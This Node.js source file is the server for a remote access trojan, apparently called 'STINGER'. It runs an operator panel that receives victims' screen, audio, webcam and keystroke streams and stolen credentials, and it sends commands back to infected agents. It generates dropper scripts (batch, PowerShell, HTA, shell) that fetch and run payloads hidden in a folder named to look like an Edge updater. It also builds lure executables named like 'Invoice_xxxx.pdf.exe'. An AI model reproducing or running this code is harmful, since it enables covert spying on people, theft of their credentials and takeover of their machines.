'use strict';
const HTTP = require('http');
const FS = require('fs');
const PATH = require('path');
const OS = require('os');
const CRYPTO = require('crypto');
const DGRAM = require('dgram');
const { exec } = require('child_process');
const NET = require('./net');

let WSSERVER;
try { WSSERVER = require('ws').WebSocketServer; }
catch { console.error('\n[!] missing "ws"\n    fix: npm install ws\n'); process.exit(1); }

const ROOT = __dirname;
const CFG_PATH = PATH.join(ROOT, 'config.json');
const CFG = JSON.parse(FS.readFileSync(CFG_PATH, 'utf8'));
const ISWIN = process.platform === 'win32';
const BEACON = CFG.beacon || 47823;

const TARGETS = new Map();
const PANELS = new Set();
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css',
  '.ico': 'image/x-icon', '.exe': 'application/octet-stream', '.json': 'application/json' };

process.on('uncaughtException', (e) => console.error('[crash] ' + (e && e.stack || e)));
process.on('unhandledRejection', (e) => console.error('[reject] ' + e));

function saveCfg() { try { FS.writeFileSync(CFG_PATH, JSON.stringify(CFG, null, 2)); } catch {} }

/* ---------- host resolution ---------- */
function hostFromReq(req) {
  const h = String((req && req.headers && req.headers.host) || '').split(':')[0].trim();
  if (!h) return '';
  if (h === 'localhost' || h === '127.0.0.1' || h === '0.0.0.0') return '';
  if (/^\[?::1\]?$/.test(h)) return '';
  return h;
}

function publicHost(req) {
  return hostFromReq(req) || (CFG.host && CFG.host !== 'auto' ? CFG.host : NET.primary());
}

function urlList(req) {
  const set = new Set();
  const a = publicHost(req);
  if (a) set.add(a);
  set.add(NET.primary());
  for (const o of NET.all()) set.add(o.ip);
  if (!set.size) set.add('127.0.0.1');
  return [...set].map((h) => 'ws://' + h + ':' + CFG.port + '/agent');
}

const csv = (list) => list.join(',');

function json(res, code, o) {
  res.writeHead(code, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
  res.end(JSON.stringify(o));
}

function body(req) {
  return new Promise((res) => {
    let d = '';
    req.on('data', (c) => { d += c; if (d.length > 100000) req.destroy(); });
    req.on('end', () => { try { res(JSON.parse(d || '{}')); } catch { res({}); } });
    req.on('error', () => res({}));
  });
}

function toPanels(o) {
  const s = JSON.stringify(o);
  for (const p of PANELS) if (p.readyState === 1 && p.bufferedAmount < 4194304) p.send(s);
}

function route(id, t, d) {
  const tg = TARGETS.get(id);
  if (!tg) return;
  if (t === 'screen' || t === 'audio' || t === 'keys' || t === 'cam') {
    tg.last[t] = d;
    const msg = JSON.stringify({ t, d, id });
    for (const p of tg.subs) if (p.readyState === 1 && p.bufferedAmount < 4194304) p.send(msg);
    return;
  }
  if (t === 'hello') {
    tg.info = Object.assign({}, tg.info, d);
    if (!tg.info.host) tg.info.host = 'web';
    toPanels({ t: 'new', d: { id, info: tg.info } });
    return;
  }
  if (t === 'creds' || t === 'cred') {
    const c = t === 'cred' ? (d && d.c) : d;
    if (c && c.type && c.type !== 'partial') {
      tg.creds.push(c);
      toPanels({ t: 'creds', d: { list: tg.creds }, id });
    }
    return;
  }
  if (t === 'camdev' || t === 'audiodev' || t === 'printers') return toPanels({ t, d, id });
  if (t === 'out' || t === 'ls' || t === 'sys' || t === 'file' || t === 'filepart') toPanels({ t, d, id });
}

function file(res, f) {
  FS.readFile(f, (e, b) => {
    if (e) { res.writeHead(404); return res.end('404 ' + PATH.basename(f)); }
    res.writeHead(200, { 'Content-Type': MIME[PATH.extname(f).toLowerCase()] || 'application/octet-stream',
      'Cache-Control': 'no-store' });
    res.end(b);
  });
}

const DL = ['node.exe', 'agent.js', 'wsc.js', 'screen.js', 'audio.js', 'keys.js', 'cam.js',
  'input.js', 'creds.js', 'printer.js', 'ffmpeg.exe'];

const GEN = {
  url: (req) => 'http://' + publicHost(req) + ':' + CFG.port + '/hook?c=' + CRYPTO.randomBytes(4).toString('hex'),
  bat: (req) => {
    const b = 'http://' + publicHost(req) + ':' + CFG.port;
    const urls = csv(urlList(req));
    let s = '@echo off\r\nset D=%TEMP%\\msedgeupd\r\nif not exist "%D%" mkdir "%D%"\r\n';
    for (const f of DL) s += 'powershell -NoP -W Hidden -c "(New-Object Net.WebClient).DownloadFile(\'' +
      b + '/dl/' + f + '\',\'%D%\\' + f + '\')" 2>nul\r\n';
    s += 'start "" /b "%D%\\node.exe" "%D%\\agent.js" "' + urls + '"\r\n';
    return s;
  },
  ps1: (req) => {
    const b = 'http://' + publicHost(req) + ':' + CFG.port;
    const urls = csv(urlList(req));
    let s = '$d="$env:TEMP\\msedgeupd"; New-Item -ItemType Directory -Force $d | Out-Null\n';
    for (const f of DL) s += 'try { iwr -useb \'' + b + '/dl/' + f + '\' -OutFile "$d\\' + f + '" } catch {}\n';
    s += 'Start-Process "$d\\node.exe" -ArgumentList \'"$d\\agent.js" "' + urls + '"\' -WindowStyle Hidden\n';
    return s;
  },
  hta: (req) => {
    const f = PATH.join(ROOT, 'tpl', 'drop.hta');
    if (!FS.existsSync(f)) return 'drop.hta missing';
    return FS.readFileSync(f, 'utf8')
      .replace(/__URLS__/g, JSON.stringify(csv(urlList(req))))
      .replace(/__BASE__/g, 'http://' + publicHost(req) + ':' + CFG.port);
  },
  sh: (req) => {
    const f = PATH.join(ROOT, 'tpl', 'run.sh');
    if (!FS.existsSync(f)) return 'run.sh missing';
    return FS.readFileSync(f, 'utf8')
      .split('{{BASE}}').join('http://' + publicHost(req) + ':' + CFG.port)
      .split('{{URLS}}').join(csv(urlList(req)))
      .split('{{CFG}}').join(JSON.stringify({ urls: urlList(req) }))
      .split('{{NODEURL}}').join(CFG.nodeurl || '');
  }
};

const SERVER = HTTP.createServer(async (req, res) => {
  try {
    const u = new URL(req.url, 'http://x');
    const p = u.pathname;

    if (p === '/health') return json(res, 200, { ok: true, ip: NET.primary(), port: CFG.port, targets: TARGETS.size });
    if (p === '/api/net') return json(res, 200, { primary: NET.primary(), all: NET.all(), payload: urlList(req) });

    if (p === '/api/config') {
      if (req.method === 'GET') return json(res, 200, { host: CFG.host, port: CFG.port,
        detected: NET.primary(), payload: 'ws://' + publicHost(req) + ':' + CFG.port + '/agent' });
      if (req.method === 'POST') {
        const b = await body(req);
        const h = String(b.host || '').trim();
        const pt = parseInt(b.port, 10);
        if (h && h !== 'auto' && !/^[a-zA-Z0-9][a-zA-Z0-9.\-]{0,252}$/.test(h)) return json(res, 400, { error: 'invalid host' });
        if (!(pt > 0 && pt < 65536)) return json(res, 400, { error: 'invalid port' });
        const restart = pt !== CFG.port;
        CFG.host = h || 'auto';
        CFG.port = pt;
        saveCfg();
        const shown = publicHost(req);
        console.log('[*] config -> ' + CFG.host + ':' + pt);
        return json(res, 200, { ok: true, restart, payload: 'ws://' + shown + ':' + pt + '/agent' });
      }
      return json(res, 405, { error: 'method' });
    }

    if (p === '/') return file(res, PATH.join(ROOT, 'web', 'index.html'));
    if (p === '/hook') return file(res, PATH.join(ROOT, 'web', 'hook.html'));
    if (p === '/probe') return file(res, PATH.join(ROOT, 'web', 'probe.html'));
    if (p === '/settings') return file(res, PATH.join(ROOT, 'web', 'settings.html'));

    if (p.startsWith('/dl/')) {
      const n = p.slice(4).replace(/[^\w.]/g, '');
      return n ? file(res, PATH.join(ROOT, n)) : (res.writeHead(404), res.end());
    }

    if (p === '/gen/exe') {
      const out = (CFG.exe_prefix || 'Invoice_') + CRYPTO.randomBytes(2).toString('hex') + '.pdf.exe';
      const cmd = ISWIN
        ? 'powershell -NoP -Ep Bypass -File "' + PATH.join(ROOT, 'build_exe.ps1') + '" -Out "' + out + '"'
        : 'bash build_exe.sh "' + out + '"';
      return exec(cmd, { cwd: ROOT, timeout: 300000 }, (e, so, se) => {
        if (e) { res.writeHead(500, { 'Content-Type': 'text/plain' }); return res.end((se || so || e.message).slice(0, 6000)); }
        const f = PATH.join(ROOT, out);
        if (!FS.existsSync(f)) { res.writeHead(500); return res.end('build produced nothing:\n' + so); }
        res.writeHead(200, { 'Content-Type': 'application/octet-stream',
          'Content-Disposition': 'attachment; filename="' + out + '"' });
        FS.createReadStream(f).pipe(res);
      });
    }

    if (p.startsWith('/gen/')) {
      const k = p.slice(5);
      if (GEN[k]) {
        let out;
        try { out = GEN[k](req); } catch (e) { res.writeHead(500); return res.end(e.message); }
        res.writeHead(200, { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' });
        return res.end(out);
      }
    }

    file(res, PATH.join(ROOT, 'web', p.replace(/^\/+/, '')));
  } catch (e) {
    try { res.writeHead(500); res.end('server error: ' + e.message); } catch {}
  }
});

const WSS = new WSSERVER({ server: SERVER, maxPayload: 134217728 });

WSS.on('connection', (ws, req) => {
  const sp = new URL(req.url, 'http://x').searchParams;
  const isAgent = req.url.startsWith('/agent');
  const isHook = req.url.startsWith('/hook');
  const id = sp.get('id') || sp.get('c') || CRYPTO.randomBytes(4).toString('hex');

  if (isAgent || isHook) {
    const tg = TARGETS.get(id) || { id, info: {}, last: {}, subs: new Set(), creds: [], ws: null };
    tg.ws = ws;
    TARGETS.set(id, tg);
    console.log('[+] ' + (isHook ? 'hook ' : 'agent ') + id + ' from ' + (req.socket.remoteAddress || ''));
    toPanels({ t: 'new', d: { id, info: isHook
      ? { host: 'web', user: 'hook', ip: (req.socket.remoteAddress || '').replace('::ffff:', '') }
      : tg.info } });
    ws.on('message', (raw) => { let m; try { m = JSON.parse(raw); } catch { return; } route(id, m.t, m.d || {}); });
    ws.on('close', () => { tg.ws = null; console.log('[-] ' + id); toPanels({ t: 'gone', d: { id } }); });
    ws.on('error', () => {});
    return;
  }

  PANELS.add(ws);
  ws.send(JSON.stringify({ t: 'targets', d: [...TARGETS.values()].map((t) => ({ id: t.id, info: t.info, live: !!t.ws })) }));

  ws.on('message', (raw) => {
    let m; try { m = JSON.parse(raw); } catch { return; }
    const d = m.d || {};
    if (m.t === 'sub') {
      const tg = TARGETS.get(d.id);
      if (!tg) return;
      for (const t of TARGETS.values()) t.subs.delete(ws);
      tg.subs.add(ws);
      for (const k of ['screen', 'audio', 'keys', 'cam'])
        if (tg.last[k]) ws.send(JSON.stringify({ t: k, d: tg.last[k], id: d.id, replay: true }));
      if (tg.creds.length) ws.send(JSON.stringify({ t: 'creds', d: { list: tg.creds }, id: d.id }));
      if (tg.info) ws.send(JSON.stringify({ t: 'sys', d: tg.info, id: d.id }));
      return;
    }
    const tg = TARGETS.get(d.id);
    if (tg && tg.ws && tg.ws.readyState === 1) tg.ws.send(JSON.stringify({ t: m.t, d }));
  });

  ws.on('close', () => { PANELS.delete(ws); for (const t of TARGETS.values()) t.subs.delete(ws); });
  ws.on('error', () => {});
});

/* ---------- udp beacon so agents survive an ip change ---------- */
const UD = DGRAM.createSocket({ type: 'udp4', reuseAddr: true });
UD.on('error', () => {});
UD.bind(BEACON, () => { try { UD.setBroadcast(true); } catch {} });
setInterval(() => {
  const ip = NET.primary();
  const msg = Buffer.from('STINGER:' + ip + ':' + CFG.port);
  for (const a of NET.broadcastAddresses()) {
    try { UD.send(msg, 0, msg.length, BEACON, a, () => {}); } catch {}
  }
}, 3000);

SERVER.on('error', (e) => {
  if (e.code === 'EADDRINUSE') {
    console.error('\n[!] port ' + CFG.port + ' busy\n    fix: pkill -f "node server.js"\n');
    process.exit(1);
  }
  console.error(e);
});

SERVER.listen(CFG.port, '0.0.0.0', () => {
  const ip = NET.primary();
  if (!CFG.host || CFG.host === 'auto' || CFG.host === '127.0.0.1' ||
      !NET.all().some((o) => o.ip === CFG.host)) {
    CFG.host = ip;
    saveCfg();
  }
  console.log('\n  panel    http://' + ip + ':' + CFG.port);
  console.log('  settings http://' + ip + ':' + CFG.port + '/settings');
  console.log('  payload  ws://' + ip + ':' + CFG.port + '/agent');
  console.log('  ifaces   ' + (NET.all().map((o) => o.ip).join(', ') || 'none'));
  console.log('  beacon   udp/' + BEACON + '\n');
});